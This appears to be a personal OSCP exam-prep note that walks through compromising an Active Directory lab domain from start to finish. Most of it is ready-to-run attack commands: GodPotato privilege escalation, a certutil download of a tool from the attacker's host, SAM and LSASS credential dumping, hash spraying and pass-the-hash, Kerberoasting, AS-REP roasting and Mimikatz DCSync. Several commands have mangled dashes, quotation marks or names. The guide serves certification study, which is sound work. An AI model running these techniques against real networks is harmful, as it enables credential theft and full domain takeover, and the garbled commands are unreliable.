
==🟠Use this as a brief overview of how an active directory OSCP lab would run.==

### Phase 1 — Escalate on the First Machine You Already Have Credentials (Assumed Breach)

In current OSCP AD sets, you don’t need to “find” your way in.  
You’re handed low-privilege domain credentials at the start.  
Something like:

> Username: john.doe  
> Password: Welcome1!  
> Domain: corp.local

Your first job is to understand what you have access to with  
these creds before touching any machine.

From Kali, start enumerating immediately:

# Check what machines you can reach

> crackmapexec smb 10.10.10.0/24 -u john.doe -p ‘Welcome1!’

# Check WinRM access (Pwn3d! = shell available)

> crackmapexec winrm 10.10.10.0/24 -u john.doe -p ‘Welcome1!’

# Connect to the machine you have WinRM on

> evil-winrm -i 10.10.10.x -u john.doe -p ‘Welcome1!’

### Phase 2 — Own the First Machine Before Touching AD

You’re inside as a low-priv domain user.  
Before running to BloodHound, own this machine first.

**Step 1 — Check your privileges immediately:**

> whoami /priv

If you see SeImpersonatePrivilege — stop everything and run GodPotato:

For example:-

> .\GodPotato-NET4.exe -cmd “cmd /c whoami”  
> # Output: nt authority\system

![[Pasted image 20261130140948.png]]

![[Pasted image 20261130140959.png]]

Godpotato seimpersonate privilege abuse

the `whoami /priv` output with `SeImpersonatePrivilege` set to Enabled. 
That’s your signal that this attack might work.

The second screenshot shows GodPotato running. The last line confirms it: `NT AUTHORITY\SYSTEM`, which means the command executed with SYSTEM privileges.

In this case, it was used to reset the administrator password. This works because GodPotato abuses the impersonation privilege through a named pipe chain.

**Step 2 — Password mining before winPEAS.**

Check obvious places first — these are faster and often enough:

```
# Stored Windows credentials  
cmdkey /list

# PowerShell history (gold mine in OSCP labs)  
type C:\Users\john.doe\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

For example: 

![[Pasted image 20261130141048.png]]

This is more useful than it looks.

In this case, the Administrator’s PowerShell history contained a command that included credentials passed as arguments — in plain text, right in the history file.

Admins often test things manually and forget that PowerShell logs everything.

Always check the history files for all users, not just the current one.

> # Config files, web app configs, unattended install files  

```
 dir /s /b *pass* *cred* *config* *vnc* *.xml 2>nul
# Check other user home directories  
dir C:\Users\
```



**Step 3 — Run winPEAS (Last Resort Only)**  
If Steps 1 and 2 give nothing — now run winPEAS. It is thorough but noisy and slow. Don’t reach for it first.

> Upload and run winPEAS:

```
certutil -urlcache -f http://<kali-ip:8080/winPEASany.exe wp.exe  
.\wp.exe
```

Look for:  
- SeImpersonatePrivilege → GodPotato  
- Unquoted service paths → sc exploit  
- Writable service binary → replace and restart  
- Stored credentials → cmdkey /list

### Phase 3 — SAM Dump and Hash Spraying (Once You Have SYSTEM)

Once you’re SYSTEM, your next move is always to dump the SAM.  
Two scenarios depending on how you got in:

**_Scenario A — Shell via evil-winrm_**  
If you connected using evil-winrm, you can download the hive files  
directly without any file transfer hassle:

```
reg save HKLM\SAM sam  
reg save HKLM\SYSTEM system

download sam  
download system
```

Files land directly in your current Kali directory. Then:

> impacket-secretsdump LOCAL -sam sam -system system

**_Scenario B — Windows.old Found on the Machine_**  
Always check for Windows.old — it’s an old Windows installation  
left behind after an OS upgrade. It contains a copy of the old SAM  
and SYSTEM files, completely unprotected.

windows.old file found in C drive

```
dir C:\Windows.old\Windows\System32\\
```


> If you see SAM and SYSTEM sitting there — grab them directly using ‘download’ feature of evilwinrm:

```
download C:\Windows.old\Windows\System32\SAM  
download C:\Windows.old\Windows\System32\SYSTEM
```

Files land directly in your current Kali directory. Then run impacket-secretsdump to extract the hashedpasswords from SAM and SYSTEM files.

```
impacket-secretsdump LOCAL -sam SAM -system SYSTEM
```

using impacket-secretsdump to extract hashed passwords

No registry save is needed, and you don’t need SYSTEM privileges to copy these files.

This is one of the easiest ways to find credentials in the OSCP labs, but many people skip checking Windows.old and miss it.

or try to crack the hashes

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash --format=nt
```

show already cracked password if you forget to record it

```
john --show --format=NT hash
```

Now spray the hashes across the subnet:  

```
crackmapexec smb 10.10.10.0/24 -u administrator \ -H <NTLM_HASH> — local-auth
```

Any (Pwn3d!) response means that machine shares the same local  
admin password.


> Reused local admin passwords are extremely common in OSCP AD labs — one hash can open multiple machines.

Connect and repeat:

```
evil-winrm -i 10.10.10.x -u administrator -H <NTLM_HASH>
```

### Phase 4 — BloodHound Is Non-Negotiable

Run BloodHound before anything else. It maps the entire domain  
attack path for you — users, groups, permissions, and the shortest  
route to Domain Admin.

You have two ways to run SharpHound depending on your situation:

**_Method A — SharpHound.ps1 (PowerShell — Most Common in Labs)_**  
Download SharpHound from:  
[https://github.com/BloodHoundAD/SharpHound/releases](https://github.com/BloodHoundAD/SharpHound/releases)

Upload to the target and import into memory:

```
 cd .\Downloads\  
powershell -ep bypass  
Import-Module .\SharpHound.ps1
```

Run the full collection:

```
 Invoke-BloodHound -CollectionMethod All \  
-OutputDirectory C:\Users\john.doe\Desktop\ \  
-OutputPrefix “corp audit”
```

-CollectionMethod All collects almost everything except local  
group policies. SharpHound automatically zips the output JSON files:

for example:- corp audit_20240810201601_BloodHound.zip

Transfer the zip back to Kali:

> # In evil-winrm  

```
download “corp audit_20240810201601_BloodHound.zip”
```

**_Method B — bloodhound-python (From Kali — No Upload Needed)_**  
This is the cleaner option when you have valid domain credentials  
but don’t want to upload anything to the target. Runs entirely  
from your Kali machine.

```
 bloodhound-python — dns-tcp -ns DC-IP \ -d domain.local -u username -p ‘password’ -c all
```

bloodhound-python usage

This comes up a lot in labs.

You crack an Administrator NTLM hash, log in, and realize the machine is a dead end with no useful privileges.

Instead of guessing what to do next, use those credentials with bloodhound-python and let BloodHound map out your next move.

The output is saved as JSON files on Kali — just import them into the BloodHound GUI and continue from there.

**_Once Imported — Run These Queries First_**  
→ Find Shortest Paths to Domain Admins  
→ Find Principals with DCSync Rights  
→ Find Kerberoastable Users  
→ Find AS-REP Roastable Users  
→ Find Computers with Unconstrained Delegation

For example:- See this generic all attack scenario found using bloodhound.

In this PoC, the BloodHound output shows that the user has First Degree Object Control over the Domain Controller object via GenericAll.

This level of access allows direct modification of the target object’s attributes.

As a result, it can be abused to configure Resource-Based Constrained Delegation (RBCD) by adding a controlled machine account and setting the appropriate delegation rights on the Domain Controller.

Bloodhound shows you the exact attack path visually.  
Don’t guess. Follow the arrows.

### Phase 5 — Kerberoasting

If Bloodhound shows Kerberoastable accounts, this is your  
fastest path to credentials.

**_From Windows (Rubeus):_**

```
.\Rubeus.exe kerberoast /outfile:hashes.txt
```

Ran Rubeus kerberoast — identified one Kerberoastable user (svc_mssql) with an active service principal name. RC4_HMAC_DEFAULT encryption means the hash is directly crackable with Hashcat.

To export the hash in a clean format for Hashcat, Rubeus was run with the `/outfile` flag.

The hashes were written directly to `C:\Users\Public\hashes`, making them easy to transfer to Kali for cracking.

```
.\Rubeus.exe kerberoast /outfile:hashes
```

Transferred the hashes file to Kali and ran John against it with  
rockyou.txt. Both hashes cracked successfully — passwords were  
weak and in the wordlist.

```
john hashes — wordlist=~/oscp-tools/wordlists/rockyou.txt
```
**_From Kali (no Windows shell needed):_**

```
python3 GetUserSPNs.py domain.local/user:pass \  
> -dc-ip 10.10.10.x -outputfile hashes.txt
```

Crack with Hashcat:

```
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt
```

In OSCP labs, crackable Kerberoast hashes are very common.  
Always try rockyou first.

### Phase 6 — AS-REP Roasting (When You Have a User List)

If you have a list of usernames but no passwords, check for  
accounts with pre-authentication disabled:

For example:-

Run impacket-GetNPUsers against the domain to find accounts with Kerberos pre-authentication disabled. Get an AS-REP hash back immediately — saved directly to hashes.txt.

```
impacket-GetNPUsers domain/user -dc-ip 10.10.10.x \ -request -outputfile hashes.txt
```

AS-REP roasting attack

Then transfer hashes.txt to Kali and run John against it. Use the rockyou.txt wordlist.

```
john hashes.txt — wordlist=~/oscp-tools/wordlists/rockyou.txt
```

Cracking AS-REP roast hash using john the ripper

This is often the very first credential you get in an AD set —  
before you even have a shell.

### Phase 7 — Lateral Movement with the Credentials You Have

Once you have valid domain creds, start moving.

Test access across the subnet:

```
crackmapexec smb 10.10.10.0/24 -u user -p pass
```

Using crackmapexec for password spraying

If you see (Pwn3d!) — you have admin access on that machine.

Connect with evil-winrm:

```
evil-winrm -i 10.10.10.x -u administrator -p ‘password’
```

Or pass-the-hash if you have NTLM:

```
evil-winrm -i 10.10.10.x -u administrator -H <NTLM_HASH>
```
### Phase 8 — DCSync to Own the Domain

If BloodHound shows you (or a compromised account) has  
DCSync rights — then follow this approach.

In Mimikatz on the target:

```
privilege::debug

sekurlsa::logonpasswords  
lsadump::dcsync /user:krbtgt  
lsadump::dcsync /user:Administrato
```

Mimikatz sekurlsa::logonpasswords

Running `sekurlsa::logonpasswords` in Mimikatz dumps credentials directly from LSASS memory.

The output includes the domain, username, and NTLM hash — everything needed for a pass-the-hash attack.

This can expose hashes for multiple logged-in accounts.

If an Administrator hash is obtained, it can be reused with pass-the-hash to authenticate to other machines.

> If no DCSync rights — look for:  
> - WriteDACL on Domain object → grant yourself DCSync  
> - GenericAll on a user → reset their password  
> - GPO write access → SharpGPOAbuse

### Phase 9 — Pivoting Between AD Machines

If the DC is in a subnet you can’t reach directly from Kali,  

#### **==🟠Use Ligolo-ng.==** 

Check the ligolo section
